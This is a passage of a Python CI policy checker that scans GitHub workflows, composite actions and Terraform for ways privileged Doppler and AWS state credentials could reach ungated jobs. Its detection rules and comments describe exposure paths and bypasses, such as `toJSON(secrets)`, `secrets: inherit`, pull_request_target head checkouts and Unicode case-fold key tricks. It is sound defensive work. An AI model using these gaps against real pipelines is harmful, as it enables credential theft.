#     nobody listed, so this is an allowlist; widen it only with a reason per event;
#   * a "caller" that also carries `steps:`, `runs-on:` or `environment:` is not a pure call (GitHub
#     rejects one), so its own body must not ride on the callee's environment.
REUSABLE_CALLER_ALLOWED_TRIGGERS = {"push", "workflow_dispatch", "schedule"}
REUSABLE_LOCAL = re.compile(r"^\./\.github/(workflows/[^/@\s]+\.ya?ml)$")
def reusable_caller_covered(j):
    m = REUSABLE_LOCAL.match(str(j.body.get("uses") or "").strip())
    if not m:
        return False
    if any(k in j.body for k in ("steps", "runs-on", "environment")):
        return False
    if not j.triggers or not set(j.triggers) <= REUSABLE_CALLER_ALLOWED_TRIGGERS:
        return False
    called = [c for c in jobs if c.rel == m.group(1)]
    tb = [c for c in called if c.tier_b]
    return (bool(called) and "workflow_call" in called[0].triggers and bool(tb)
            and all(c.has_env_key and c.arms and all(a in TIER_B_ENVIRONMENTS for a in c.arms) for c in tb))
no_env = [j.id for j in tierb if not j.has_env_key and not reusable_caller_covered(j)]
check("G1b: every Tier-B job declares an `environment:` key (AC2b; a Tier-B job with none reads no "
      "environment secret and fails closed the moment the legacy fallback goes; a local reusable-workflow "
      "caller, which cannot carry one, is covered when every Tier-B job it calls declares a Tier-B "
      "environment) [%d Tier-B jobs]" % len(tierb),
      not no_env, no_env[:8])

# (#9755) An EMPTY arm (`|| ''` / `|| ""`) is a resolvable outcome but not an environment NAME:
# it binds no environment, so no ENV-scoped secret resolves on it — a Tier-B job that lands on
# it gets empty environment inputs. REPO-scoped secrets still resolve on that dispatch, so `''`
# is safe ONLY because every path that could still deliver privileged credentials on the
# unbound dispatch is separately banned: a prd_terraform read of a tier_b_names entry (G1g), a
# state write against the privileged bucket (G1h), a loader call carrying a
# `doppler-token-legacy` fallback (the first G1j `''`-arm clause), and an unconditional
# step-level or job-level reference to the repo-scoped privileged names DOPPLER_TOKEN_WRITE /
# DOPPLER_TOKEN_GIT_DATA_ROOT (the sibling clauses). The bad arms
# this row collects are the NON-EMPTY
# result literals outside the set — comparison operands have already been stripped by
# env_arms. G1h and G6a keep `all(a in TIER_B_ENVIRONMENTS)` with NO `''` exemption —
# intentional divergence: a state writer or a read-token job stays red on an unbound `''`
# dispatch, where a loader job's `''` is instead policed by the G1j clauses.
bad_arm = sorted({"%s -> %r" % (j.id, a) for j in tierb if j.arms for a in j.arms if a and a not in TIER_B_ENVIRONMENTS})
check("G1c: every non-empty arm of every Tier-B job's `environment:` is in tier_b_environments "
      "(scalar, mapping and ${{ }} forms; ${{ }} ==/!= predicate operands are not environment "
      "names; an empty `||` arm resolves to no environment — env-scoped secrets are unreachable "
      "on it, and the repo-scoped paths that still resolve are banned by G1g/G1h and the "
      "G1j `''`-arm clauses)", not bad_arm, bad_arm[:8])

# __UNPARSEABLE__ is a sentinel, not a declared environment — G1c owns it; demanding a
# deployment policy for it here would only duplicate the red under a second row.
declared = {a for j in tierb if j.arms for a in j.arms if a and a != "__UNPARSEABLE__"}
want_policy = sorted(TIER_B_ENVIRONMENTS | declared)
no_policy = [e for e in want_policy if e not in main_policy_envs]
check("G1d: every tier_b_environment, and every environment a Tier-B job declares, has a Terraform "
      "`github_repository_environment_deployment_policy` with branch_pattern = \"main\" [%d .tf files]" % n_tf,
      n_tf >= 1 and not no_policy, "missing=%s scanned_tf=%d" % (no_policy[:8], n_tf))

# G1d-bis (#9294 review round 1) -- G1d proves the policy RESOURCE names main; the block that
# ACTIVATES the custom-branch list lives on the `github_repository_environment` itself. Dropping
# `deployment_branch_policy { custom_branch_policies = true }` leaves the named list unread and
# the environment admits every branch (deploy-channel-environment.tf calls the pairing
# load-bearing). The raw resource body is parsed like the scan above -- comments-in-.tf is a
# documented residual; terraform-target-parity.test.ts strips comments and covers the ratchet
# members, so a comment cannot satisfy this row for them.
G1D_CUSTOM = re.compile(r"deployment_branch_policy\s*\{[^{}]*\bcustom_branch_policies\s*=\s*true", re.S)
no_custom = sorted(e for e in want_policy
                   if not any(env == e and G1D_CUSTOM.search(body)
                              for env, body in env_body_of.items()))
check("G1d-bis: every G1d-covered environment's `github_repository_environment` resource carries "
      "`deployment_branch_policy { custom_branch_policies = true }` -- the block that ACTIVATES "
      "the named main-only list (G1d proves the policy resource; without the block the env "
      "admits all branches) [%d env resources]" % len(env_body_of),
      n_tf >= 1 and not no_custom, "missing=%s" % no_custom[:8])

dyn = sorted({rel for rel, (_doc, text) in docs.items() if has_dynamic_secrets(raw_doc(rel, text))})
g1e_parts = []
if parse_err:
    g1e_parts.append("unparsed=%s" % parse_err[:8])
if dyn:
    g1e_parts.append("dynamic=%s" % dyn[:8])
if not docs and not parse_err:
    g1e_parts.append("0 files scanned")
check("G1e: no non-static `secrets` expression anywhere (`secrets.*`, `secrets[...]`, `toJSON(secrets)`, "
      "bare `secrets`, or newline/tab-split `secrets . NAME` in `${{ ... }}` or `if:` — it would hand every "
      "secret, the Tier-B ones included, to a job the name census cannot see)",
      len(docs) >= 1 and not parse_err and not dyn, " ".join(g1e_parts))

prt = []
for j in tierb:
    if "pull_request_target" not in j.triggers:
        continue
    if re.search(r"github\s*\.\s*event\s*\.\s*pull_request\s*\.\s*head\s*\.\s*(sha|ref)", jdump(j.body)):
        prt.append(j.id)
check("G1f: no `pull_request_target` Tier-B job checks out the pull request's own head ref",
      not prt, prt)

# AC3 — a tier_b_names read from prd_terraform outside the loader's legacy arm
PRD_TF = re.compile(r"(?:-c|--config)[= ]+['\"]?prd_terraform\b")
PRD_TF_INLINE = re.compile(r"\bDOPPLER_CONFIG=['\"]?prd_terraform\b")
DOPPLER_SECRETS_GET = re.compile(r"doppler\s+(?:[^\s;|&)]+\s+)*?secrets\s+get\s+([^;|&)]+)")
ac3 = []
# (#9927 item 8b) THERE IS NO SANCTIONED READ ANY MORE. This row used to carry a read-only-first
# ALLOWANCE (`RO_FIRST`): a Tier-A job could read `HCLOUD_TOKEN` as the second arm of a
# `HCLOUD_TOKEN_READONLY`-first read in the same step, a before-state fallback that lasted until
# operator step O5/O10. Both are done (measured 2026-10-20: the read-only name is listed in
# prd_terraform, the read/write name is gone), so the allowance has no live member left: its
# only user, the workspaces-luks-cutover volume lookup, now reads the read-only name alone. A
# read-only reader that can fall back to the destroy-capable token silently stops being
# read-only the moment the read-only secret goes missing, so the allowance is deleted rather
# than kept "for later": any read of a tier_b_names entry from prd_terraform outside the
# loader is RED, whichever name it reads first.
#
# The config can be named TWO ways, and both are the same read. `-c prd_terraform` on the
# command line, or a step (or job, or workflow) `env:` that sets `DOPPLER_CONFIG: prd_terraform`
# and lets `doppler` pick it up. The second form is how the infra-validation PR-plan step reads
# its Hetzner value, and the command-line-only form never saw it.
# (#10582 G1b PR-B) Walk composite actions under `.github/actions/**/action.y*ml` (excluding
# LOADER_REL) alongside workflow jobs; inspect full `doppler ... secrets get <args>` command spans
# (handling flags before secrets/name, quoted names/configs, variadic multi-secret args, and
# earlier-line `DOPPLER_CONFIG=prd_terraform` assignments in the same step body).
# with_ci() / ci_key(): the case-insensitive `with:` / `inputs:` key reader (#12158 review SE-1). Defined here, before
# G1j, its first caller; the full contract sits at the OPT-IN WALKER below.
# THE FOLD IS .upper() (SEC-9): the runner's OrdinalIgnoreCase compares upper-case mappings, so `ı` (U+0131) and
# `ſ` (U+017F) match `I` and `S` there. `.lower()` and `.casefold()` both leave them unmatched, so a key spelled
# `ınngeſt-flip-read-token` would opt in at run time and pass every row. `.upper()` over-matches a few expanding
# letters (`ß` -> `SS`) that the runner keeps distinct: that reds, never passes.
def ci_key(k):
    return k.upper()

def with_ci(w, key):
    """Every value whose key upper-case-folds to `key`'s, in document order ([] when `w` is not a mapping)."""
    if not isinstance(w, dict):
        return []
    return [w[k] for k in w if isinstance(k, str) and ci_key(k) == ci_key(key)]

TIER_B_NAME_SET = set(TIER_B_NAMES)
def _cfg_env_is_prd_terraform(j, st):
    for env in (st.get("env"), j.body.get("env"), (docs[j.rel][0].get("env") if isinstance(docs[j.rel][0], dict) else None)):
        if isinstance(env, dict) and str(env.get("DOPPLER_CONFIG", "")).strip() == "prd_terraform":
            return True
    return False

def _g1g_find_hits(body, cfg_env):
    code_lines = [ln for ln in body.split("\n") if not ln.lstrip().startswith("#")]
    body_inline_cfg = any(PRD_TF_INLINE.search(ln) for ln in code_lines)
    hits = []
    for line, m in cmd_sites(body, DOPPLER_SECRETS_GET):
        cmd_span = m.group(0)
        if not (PRD_TF.search(cmd_span) or body_inline_cfg or cfg_env):
            continue
        for raw_tok in m.group(1).split():
            tok = raw_tok.strip("'\"")
            if tok in TIER_B_NAME_SET:
                hits.append(tok)
    return hits

for rel, (doc, text) in sorted(docs.items()):
    if rel == LOADER_REL:
        continue
    for j in [x for x in jobs if x.rel == rel]:
        for st in j.steps:
            body = str(st.get("run") or "")
            for name in _g1g_find_hits(body, _cfg_env_is_prd_terraform(j, st)):
                ac3.append("%s [%s]" % (j.id, name))
    if rel.startswith("actions" + os.sep) and isinstance(doc, dict):
        csteps = (doc.get("runs") or {}).get("steps") if isinstance(doc.get("runs"), dict) else []
        for si, st in enumerate(csteps or []):
            if not isinstance(st, dict):
                continue
            body = str(st.get("run") or "")
            senv = st.get("env")
            cfg_env = isinstance(senv, dict) and str(senv.get("DOPPLER_CONFIG", "")).strip() == "prd_terraform"
            for name in _g1g_find_hits(body, cfg_env):
                ac3.append("%s::step[%d] [%s]" % (rel, si, name))
check("G1g: no workflow or composite action step reads a tier_b_names entry from `prd_terraform` (`-c prd_terraform` or a "
      "DOPPLER_CONFIG env) outside the loader (%s), and there is no read-only-first allowance [AC3, #9927 8b, #10582]"
      % os.path.join(".github", LOADER_REL), not ac3, sorted(set(ac3))[:8])

# (#9927 item 8b) G1j -- the CALLER INVARIANT that replaces the committed caller-audit file. Every
# job that calls the loader declares a Tier-B `environment:`, so it takes the Tier-B arm on main and
# cannot be in the loader's legacy arm. The legacy arm no longer exports a Hetzner token at all, so a
# loader job without the environment would silently lose it; this row is what makes that a RED in
# review instead of a surprise in an incident. The count is cross-checked against an independent raw
# scan of the same files (a `uses:` line, comments excluded by the anchor), so a parse that drops a
# workflow cannot shrink the population quietly, and a tree with ZERO loader jobs is a RED, not a
# vacuous green.
G1J_USES = re.compile(r"^[ \t]*-?[ \t]*uses:[ \t]*\./\.github/actions/infra-credentials/?[ \t]*(?:#.*)?$", re.M)
# (#9755 review, fix round 2) REPO-scoped privileged names resolve on EVERY dispatch —
# including the unbound `|| ''` one that binds no environment, where ENV-scoped secrets are
# unreachable but these are not. The name set: DOPPLER_TOKEN_WRITE and
# DOPPLER_TOKEN_GIT_DATA_ROOT. DOPPLER_TOKEN_INNGEST_ARM left the set with #14722 (#12158), which removes that repo
# secret from config; A12-arm-token (test-cf-account-migration-scope.sh) refuses the name in any workflow.
# DOPPLER_TOKEN_INNGEST_FLIP_READ stays in the set
# as a RE-ADD GUARD: #12158 PR 2 retires that repo secret (its one consumer reads the Tier-B copy; the secret is gone
# once PR 2's merge apply has logged the destroy), and a workflow that reads it again must meet this rule. Case-insensitive: the
# secrets context resolves `secrets.doppler_token_write` as happily as the canonical spelling.
REPO_SCOPED_PRIV = re.compile(
    r"(?<![A-Za-z0-9_])(?:DOPPLER_TOKEN_WRITE|DOPPLER_TOKEN_GIT_DATA_ROOT|DOPPLER_TOKEN_INNGEST_FLIP_READ)(?![A-Za-z0-9_])",
    re.I)
g1j_jobs, g1j_bad = [], []
for j in jobs:
    lsteps = [st for st in j.steps
              if isinstance(st.get("uses"), str) and re.match(r"^\./\.github/actions/infra-credentials/?$", st["uses"].strip())]
    if lsteps:
        g1j_jobs.append(j.id)
        if not (j.has_env_key and j.arms and all(a == "" or a in TIER_B_ENVIRONMENTS for a in j.arms)):
            g1j_bad.append("%s -> %r" % (j.id, j.arms))
        # (#9755) The empty `||` arm is safe ONLY while the loader call carries no Tier-A
        # fallback: on an unbound dispatch the Tier-B input resolves empty and the loader fails
        # closed — unless a `doppler-token-legacy` is passed, in which case the legacy arm
        # supplies credentials UNGATED on that dispatch.
        # Input names are case-insensitive at the runner (#12158 review SE-1): `Doppler-Token-Legacy:` counts too.
        # It reads through with_ci() (TD-F4), so the one fold reaches this row too.
        elif "" in j.arms and any(str(v or "") != ""
                                  for st in lsteps for v in with_ci(st.get("with"), "doppler-token-legacy")):
            g1j_bad.append("%s -> empty `||` arm while a doppler-token-legacy fallback is passed" % j.id)
    # (#9755 review, fix round 2) The sibling `''`-arm clause, for EVERY `''`-armed job (loader
    # or not — the exposure is the unbound dispatch, not the loader call): an UNCONDITIONAL
    # reference to a repo-scoped privileged name re-arms the ungated run, wherever it sits.
    #   STEP level — the WHOLE step dump, not only env:/with:: a `run:`-inline
    #     `${{ secrets.* }}` interpolates the same secret at step start, and a step `name:`
    #     carrying the token name is flagged with it (fail-loud either way). A step `if:`
    #     scopes its own reference to a condition this census cannot evaluate, so only the
    #     unconditional form is banned — the named blind spot stands (an `if:` that does not
    #     actually confine to a gated arm reads green).
    #   JOB level — the job's merged env: (j.env, the G6a jdump approach — a workflow-level
    #     env: reaches the job the same way) and a caller job's with:/secrets: blocks, where
    #     `secrets: inherit` hands EVERY repo secret — the privileged names included — to the
    #     reusable workflow. Job-level blocks carry NO `if:` exemption: a job `if:` can confine
    #     dispatches, but the live cutover job's own `if: github.event_name ==
    #     'workflow_dispatch'` shows it usually gates the EVENT, not the arm — the fail-loud
    #     direction wins, and the confined path that stays green is delivery through
    #     `if:`-gated steps.
    if j.arms and "" in j.arms:
        if any(not st.get("if") and REPO_SCOPED_PRIV.search(jdump(st)) for st in j.steps):
            g1j_bad.append("%s -> empty `||` arm while an unconditional step names a repo-scoped privileged secret" % j.id)
        if (REPO_SCOPED_PRIV.search(jdump({"env": j.env, "with": j.body.get("with"),
                                          "secrets": j.body.get("secrets")}))
                or str(j.body.get("secrets") or "").strip() == "inherit"):
            g1j_bad.append("%s -> empty `||` arm while job-level env:/with:/secrets: names a repo-scoped privileged secret (or inherits them all)" % j.id)
g1j_raw = sum(len(G1J_USES.findall(text)) for rel, (doc, text) in docs.items()
              if rel.startswith("workflows" + os.sep))
g1j_steps = sum(1 for j in jobs for st in j.steps
                if isinstance(st.get("uses"), str) and re.match(r"^\./\.github/actions/infra-credentials/?$", st["uses"].strip()))
check("G1j: every job that calls the infra-credentials loader declares a Tier-B `environment:` "
      "[%d loader jobs; %d loader steps; %d raw `uses:` lines; floor > 0 and steps == raw]"
      % (len(g1j_jobs), g1j_steps, g1j_raw),
      len(g1j_jobs) > 0 and g1j_steps == g1j_raw and not g1j_bad,
      "bad=%s jobs=%d steps=%d raw=%d" % (g1j_bad[:8], len(g1j_jobs), g1j_steps, g1j_raw))

# (#10582 G1b PR-B) G1j-ssh — every job that calls `./.github/actions/cf-tunnel-ssh-bridge`
# MUST declare a LITERAL Tier-B `environment:` (`"${{" not in str(j.env_raw)`, no `''` arm),
# spell `uses:` canonically (`./.github/actions/cf-tunnel-ssh-bridge`), and pass exact
# `${{ secrets.DOPPLER_TOKEN_SSH_BRIDGE }}` as `with.doppler-token-ssh-bridge`. No composite
# action under `.github/actions/` may wrap the bridge. Cross-checked against a broad raw `uses:`
# regex across both workflows and actions so unnormalized/remote/dropped forms fail closed.
SSH_BRIDGE_SECRET = "DOPPLER_TOKEN_SSH_BRIDGE"
G8H_SSH_REF = re.compile(r"secrets\s*(?:\.\s*%s(?![A-Za-z0-9_])|\[\s*['\"]%s['\"]\s*\])" % (SSH_BRIDGE_SECRET, SSH_BRIDGE_SECRET), re.I)
G8H_SSH_PLAIN = re.compile(r"^\$\{\{\s*secrets\s*\.\s*%s\s*\}\}$" % SSH_BRIDGE_SECRET, re.I)
G1J_SSH_CANON = "./.github/actions/cf-tunnel-ssh-bridge"
G1J_SSH_USES = re.compile(r"^[ \t]*-?[ \t]*uses:[ \t]*['\"]?[^\n#]*cf-tunnel-ssh-bridge\b", re.M)
def _ssh_bridge_target(uses):
    u = str(uses or "").strip().split("@", 1)[0]
    if u.startswith("./"):
        pth = u[2:]
    else:
        rm = re.match(r"^[^/\s]+/[^/\s]+/(\.github/.*)$", u)
        if not rm:
            return None
        pth = rm.group(1)
    pth = posixpath.normpath(pth)
    return pth[len(".github/"):] if pth.startswith(".github/") else None
def _is_ssh_bridge_uses(uses):
    return _ssh_bridge_target(uses) in ("actions/cf-tunnel-ssh-bridge", "actions/cf-tunnel-ssh-bridge/action.yml", "actions/cf-tunnel-ssh-bridge/action.yaml")
def _is_literal_tier_b(j):
    return (j.has_env_key and j.arms and len(j.arms) == 1 and j.arms[0] in TIER_B_ENVIRONMENTS
            and "${{" not in str(j.env_raw))
g1j_ssh_jobs, g1j_ssh_bad = [], []
g1j_ssh_steps = 0
for j in jobs:
    bsteps = [st for st in j.steps if isinstance(st.get("uses"), str) and _is_ssh_bridge_uses(st["uses"])]
    if not bsteps:
        continue
    g1j_ssh_jobs.append(j.id)
    g1j_ssh_steps += len(bsteps)
    if not _is_literal_tier_b(j):
        g1j_ssh_bad.append("%s cause=non_literal_env (raw=%r arms=%r)" % (j.id, j.env_raw, j.arms))
    for st in bsteps:
        if st["uses"].strip().rstrip("/") != G1J_SSH_CANON:
            g1j_ssh_bad.append("%s cause=non_canonical_uses (%r)" % (j.id, st["uses"]))
        tok_in = str((st.get("with") or {}).get("doppler-token-ssh-bridge") or "").strip()
        if not G8H_SSH_PLAIN.match(tok_in):
            g1j_ssh_bad.append("%s cause=missing_or_wrong_token_input (got=%r)" % (j.id, tok_in[:60]))
for rel, (doc, _t) in sorted(docs.items()):
    if rel.startswith("actions" + os.sep) and isinstance(doc, dict):
        for si, st in enumerate(((doc.get("runs") or {}).get("steps") or []) if isinstance(doc.get("runs"), dict) else []):
            if isinstance(st, dict) and isinstance(st.get("uses"), str) and _is_ssh_bridge_uses(st["uses"]):
                g1j_ssh_bad.append("%s::step[%d] cause=composite_wrapper_forbidden (%r)" % (rel, si, st["uses"]))
g1j_ssh_raw = sum(len(G1J_SSH_USES.findall(text)) for rel, (doc, text) in docs.items()
                  if rel.startswith("workflows" + os.sep) or rel.startswith("actions" + os.sep))
check("G1j-ssh: every job calling cf-tunnel-ssh-bridge declares a LITERAL Tier-B `environment:`, uses canonical spelling, "
      "passes exact secrets.DOPPLER_TOKEN_SSH_BRIDGE, and no composite wraps it [%d bridge jobs; %d bridge steps; %d raw `uses:` lines]"
      % (len(g1j_ssh_jobs), g1j_ssh_steps, g1j_ssh_raw),
      len(g1j_ssh_jobs) > 0 and g1j_ssh_steps == g1j_ssh_raw and not g1j_ssh_bad,
      "bad=%s jobs=%d steps=%d raw=%d" % (g1j_ssh_bad[:8], len(g1j_ssh_jobs), g1j_ssh_steps, g1j_ssh_raw))

# (#9927 D2-2 / #12158, CTO D1b/D1c build pins) — the environment-scoped-name clause. The new
# write token reaches CI ONLY as the `inngest-cutover` environment secret
# DOPPLER_TOKEN_INNGEST_CUTOVER_WRITE: its name may appear ONLY in cutover-inngest.yml, ONLY on
# steps gated to rollback or resume, and NEVER in the shared Tier-B loader (a loader carriage
# or a second file would re-widen delivery beyond the gated environment). Case-insensitive:
# the secrets context resolves `secrets.doppler_token_inngest_cutover_write` too.
NEW_WRITE_SECRET_RE = re.compile(r"(?<![A-Za-z0-9_])doppler_token_inngest_cutover_write(?![A-Za-z0-9_])", re.I)
g1k_bad = []
for rel, (doc, text) in docs.items():
    if not NEW_WRITE_SECRET_RE.search(text):
        continue
    if rel != os.path.join("workflows", "cutover-inngest.yml"):
        g1k_bad.append("%s names DOPPLER_TOKEN_INNGEST_CUTOVER_WRITE outside cutover-inngest.yml" % rel)
        continue
    for jj in [x for x in jobs if x.rel == rel]:
        for st in jj.steps:
            if NEW_WRITE_SECRET_RE.search(jdump(st)):
                cond = str(st.get("if") or "")
                if not ("rollback" in cond and "resume" in cond):
                    g1k_bad.append("%s::%s step names DOPPLER_TOKEN_INNGEST_CUTOVER_WRITE without a rollback/resume `if:`"
                                   % (rel, st.get("name") or "<unnamed>"))
check("G1k: DOPPLER_TOKEN_INNGEST_CUTOVER_WRITE appears only in cutover-inngest.yml, only on "
      "rollback/resume-gated steps, never in the Tier-B loader (D2-2 env-scoped-name clause)",
      not g1k_bad, g1k_bad[:8])

# (#9294 PR-B) G1l — the deploy-channel family boundary. A workflow job may name the trio only
# when it declares a LITERAL Tier-B environment: post-migration the narrow loader exports the
# family as ambient job env, so every legitimate naming site is a job bound to `deploy-channel`
# (or another Tier-B member). "Names" means ANY occurrence in the job's serialized body — a
# `secrets.<trio>` bind, a `doppler` read of a trio name, an `env:`/`with:`/`run:` mention — or a
# workflow-level `env:`/`secrets:`/`on:` block naming the family, which attributes the name to
# EVERY job in that file. An `${{ }}` environment expression is NOT a literal env: its result
# arms are parsed per dispatch and a naming job behind one could still resolve a non-Tier-B arm,
# so expression-env jobs must not name the family at all (cutover-inngest drops it entirely).
# The lookarounds keep `WEBHOOK_DEPLOY_SECRET_NEXT` (the rotation machinery, excluded) and the
# `_NOT_SET` placeholder names from matching.
TRIO_NAMES = DEPLOY_CHANNEL_TRIO_NAMES + SSH_BRIDGE_TRIO_NAMES
# Case-insensitive: the secrets context resolves case-insensitively, so a lowercase
# `secrets.webhook_deploy_secret` bind is the same acquisition (structural-enumeration seat,
# #13006 review). Overcounting lowercase inert text is the safe direction for a boundary guard.
TRIO_REF = re.compile(r"(?<![A-Za-z0-9_])(?:" + "|".join(re.escape(x) for x in TRIO_NAMES) + r")(?![A-Za-z0-9_])", re.I)
g1l_bad = []
for rel, (doc, _t) in sorted(docs.items()):
    if not isinstance(doc, dict):
        continue
    wf_names = bool(TRIO_REF.search(jdump({"env": doc.get("env"), "secrets": doc.get("secrets"),
                                           "on": doc.get("on") or doc.get(True)})))
    for j in [x for x in jobs if x.rel == rel]:
        if not (wf_names or TRIO_REF.search(j.dump)):
            continue
        # Literalness is enforced on the RAW value, not the parsed arms: `env_arms` extracts a
        # quoted literal out of an expression, so `${{ inputs.e || 'deploy-channel' }}` yields the
        # same single in-set arm as the scalar — while resolving to a caller-controlled or empty
        # environment at runtime (test-design reviewer P1, structural-enumeration row 17). A job
        # whose environment is an expression of any shape may not name the family, full stop; the
        # D-6 cutover expression arms are unaffected because those jobs carry no trio reference.
        if not _is_literal_tier_b(j):
            g1l_bad.append(j.id)
check("G1l: no workflow job names the deploy-channel or ssh-bridge trio unless it declares a LITERAL Tier-B "
      "environment — a `secrets.<trio>` bind, a `doppler` read of a trio name, or a workflow-level "
      "`env:`/`secrets:`/`on:` block all count as naming; an `${{ }}` arm expression is not literal "
      "(its arms could resolve a non-member), and all 6 trio names are TIER_B_NAMES members so a "
      "prd_terraform `doppler secrets get` outside the loader is separately banned by G1g",
      not g1l_bad, sorted(set(g1l_bad))[:8])

# AC7b limb 2 — every writer of the shared or PR-readable state bucket is literal main-only Tier B
writers = []
if parse_err:
    writers.append("parse_err:%s" % sorted(parse_err)[0])
for j in jobs:
    for s in _g1h_job_steps(j):
        if not G1H_STATE_WRITE.search(str(_ci_get_dict(s, "run") or "")):
            continue
        hit_wds = _g1h_step_wds(j, s) & state_roots
        if hit_wds and not (_is_literal_tier_b(j) and all(a in main_policy_envs for a in j.arms)):
            writers.append("%s [%s]" % (j.id, ",".join(sorted(hit_wds))))
for rel, (doc, _raw) in sorted(docs.items()):
    if not isinstance(doc, dict):
        continue
    if rel.startswith("workflows" + os.sep):
        for k, v in doc.items():
            if isinstance(k, str) and k != "jobs" and k.lower() == "jobs":
                if any(G1H_STATE_WRITE.search(sc) for sc in _iter_yaml_scalars(v)):
                    writers.append("%s [non-canonical-jobs-key]" % rel)
    elif rel.startswith("actions" + os.sep):
        if any(G1H_STATE_WRITE.search(sc) for sc in _iter_yaml_scalars(doc)):
            writers.append("composite:%s [state-write-in-action]" % rel)
for _lad in sorted(_local_action_dirs):
    for _ldp, _ldn, _lfn in os.walk(_lad, followlinks=False):
        _ldn[:] = [d for d in sorted(_ldn) if d not in G9_PRUNE_DIRS and not os.path.islink(os.path.join(_ldp, d))]
        for _lf in sorted(_lfn):
            _lfp = os.path.join(_ldp, _lf)
            if os.path.islink(_lfp):
                continue
            try:
                with open(_lfp, "rb") as _fh:
                    _head = _fh.read(8192)
                    if b"\x00" in _head:
                        continue
                    _raw_l = (_head + _fh.read()).decode("utf-8", errors="replace")
            except Exception:
                continue
            if _lf in ("action.yml", "action.yaml"):
                try:
                    _ldoc = yaml.safe_load(_raw_l)
                    if any(G1H_STATE_WRITE.search(sc) for sc in _iter_yaml_scalars(_ldoc)):
                        writers.append("local-action:%s [state-write-in-action]" % os.path.relpath(_lfp, REPO).replace(os.sep, "/"))
                except Exception:
                    writers.append("local-action:%s [parse_err]" % os.path.relpath(_lfp, REPO).replace(os.sep, "/"))
            elif G1H_STATE_WRITE.search(_raw_l):
                writers.append("local-action:%s [state-write-in-action]" % os.path.relpath(_lfp, REPO).replace(os.sep, "/"))
check("G1h: every job writing state against a `%s`/`%s`-backed root declares a literal main-only Tier-B environment [AC7b; "
      "%d such roots]" % (PRIV_STATE_BUCKET, PR_READABLE_STATE_BUCKET, len(state_roots)), not writers, sorted(set(writers))[:8])

# AC7b limb 1 — the backend-credential steps read TF_STATE_AWS_* first
# Does the LOADER alias the Tier-B state pair onto the plain backend names? This is what
# licenses the `${AWS_ACCESS_KEY_ID:-...}` form below. Read from the loader action, so the
# licence disappears the moment the alias does.
# Read in COMMAND POSITION, not as raw substrings. Two bare `in` tests over the whole text
# of action.yml were satisfiable by a single COMMENT line naming both tokens: replacing the
# two real alias `printf`s with `:` and leaving a comment behind kept `loader_aliases` True,
# G1i green, and 21 of the 22 live extract steps depending on an alias that no longer
# existed. That is the worst shape a composition check can take -- it licenses an exemption
# somewhere else, so the damage is not local to the line that is wrong.
_loader_doc, _loader_text = docs.get(LOADER_REL, ({}, ""))
_loader_runs = "\n".join(step_bodies(_loader_doc))
ALIAS_EXPORT = re.compile(r"printf\s+'AWS_(ACCESS_KEY_ID|SECRET_ACCESS_KEY)<<")
_alias_hits = {m.group(1) for _l, m in cmd_sites(_loader_runs, ALIAS_EXPORT)}
# Second clause: the aliased value must be SOURCED from the Tier-B name. The alias is
# `printf 'AWS_ACCESS_KEY_ID<<...' "$adelim" "$tf_id"`, and `$tf_id` is filled by a jq read
# of `.TF_STATE_AWS_ACCESS_KEY_ID` -- which is a jq FILTER, not a command, so cmd_sites
# correctly does not see it. Match it in the shell source with comments stripped instead:
# an alias that exports the plain names from something OTHER than the Tier-B pair is the R7
# defect, and would satisfy the first clause alone.
_loader_code = "\n".join(
    ln for ln in _loader_runs.split("\n") if not ln.lstrip().startswith("#")
)
loader_aliases = (
    _alias_hits == {"ACCESS_KEY_ID", "SECRET_ACCESS_KEY"}
    and "TF_STATE_AWS_ACCESS_KEY_ID" in _loader_code
    and "TF_STATE_AWS_SECRET_ACCESS_KEY" in _loader_code
)
# And the licence is worth its own verdict rather than only a silent input to G1i: when it
# is False, every `${AWS_ACCESS_KEY_ID:-...}` site below loses its exemption at once, and a
# reader needs to know that happened HERE rather than inferring it from 22 downstream rows.
check("G1i-pre: the loader exports BOTH backend aliases in command position, so the "
      "`${AWS_ACCESS_KEY_ID:-<legacy>}` form the extract steps use is genuinely backed "
      "[aliases found: %s]" % (sorted(_alias_hits) or "none"),
      loader_aliases, "alias_hits=%s" % sorted(_alias_hits))

EXTRACT = re.compile(r"extract\s+(r2\s+)?backend\s+credentials", re.I)
bad_extract, n_extract = [], 0
for j in tierb:
    for s in j.steps:
        body = CONT.sub(" ", str(s.get("run") or ""))
        if not (EXTRACT.search(str(s.get("name") or "")) or
                re.search(r"AWS_(ACCESS_KEY_ID|SECRET_ACCESS_KEY)\s*=", body)):
            continue
        n_extract += 1
        # Either Tier-B backend pair counts: `TF_STATE_AWS_*` for the shared
        # `soleur-terraform-state` roots, `GIT_DATA_ROOT_STATE_AWS_*` for the root-key root, whose
        # state moved to `soleur-terraform-state-privileged` (ADR-241 D3/D7). Both are loader
        # exports; what the row forbids is reading the `prd_terraform` pair FIRST.
        # A THIRD accepted form, and it is the one the implementation actually uses:
        # `${AWS_ACCESS_KEY_ID:-<legacy read>}`, where the plain name is supplied by the
        # LOADER, which aliases the Tier-B TF_STATE_AWS_* pair onto it.
        #
        # AC7b's literal wording says the STEP must name TF_STATE_AWS_*. Aliasing in the
        # loader satisfies the same PROPERTY -- the Tier-B read/write key is preferred and
        # the prd_terraform pair is only the fallback -- and satisfies it more completely,
        # because it also reaches extract steps nobody edited. Pinning the literal wording
        # would be pinning one implementation of the property.
        #
        # The teeth are preserved by COMPOSITION, not by trust: `loader_aliases` below is
        # read from the loader action itself, so deleting the alias there makes every site
        # using this form red at once. Without that check this limb would be an
        # unconditional exemption.
        alias_forms = ("${AWS_ACCESS_KEY_ID:-", "${AWS_SECRET_ACCESS_KEY:-") if loader_aliases else ()
        i_tf = min([body.index(x) for x in ("${TF_STATE_AWS_ACCESS_KEY_ID", "$TF_STATE_AWS_ACCESS_KEY_ID",
                                            "${GIT_DATA_ROOT_STATE_AWS_ACCESS_KEY_ID", "$GIT_DATA_ROOT_STATE_AWS_ACCESS_KEY_ID")
                                           + alias_forms
                    if x in body] or [len(body) + 1])
        i_legacy = min([m.start() for m in re.finditer(r"doppler\s+secrets\s+get\s+AWS_ACCESS_KEY_ID", body)] or [len(body) + 2])
        if i_tf > i_legacy:
            bad_extract.append("%s [%s]" % (j.id, (s.get("name") or "<unnamed>")))
check("G1i: every \"Extract backend credentials\"-shaped step in a Tier-B job reads its Tier-B "
      "backend pair (TF_STATE_AWS_*, or GIT_DATA_ROOT_STATE_AWS_* for the root-key root) before any "
      "prd_terraform AWS_* fallback [AC7b; %d such steps]" % n_extract,
      not bad_extract, sorted(set(bad_extract))[:8])

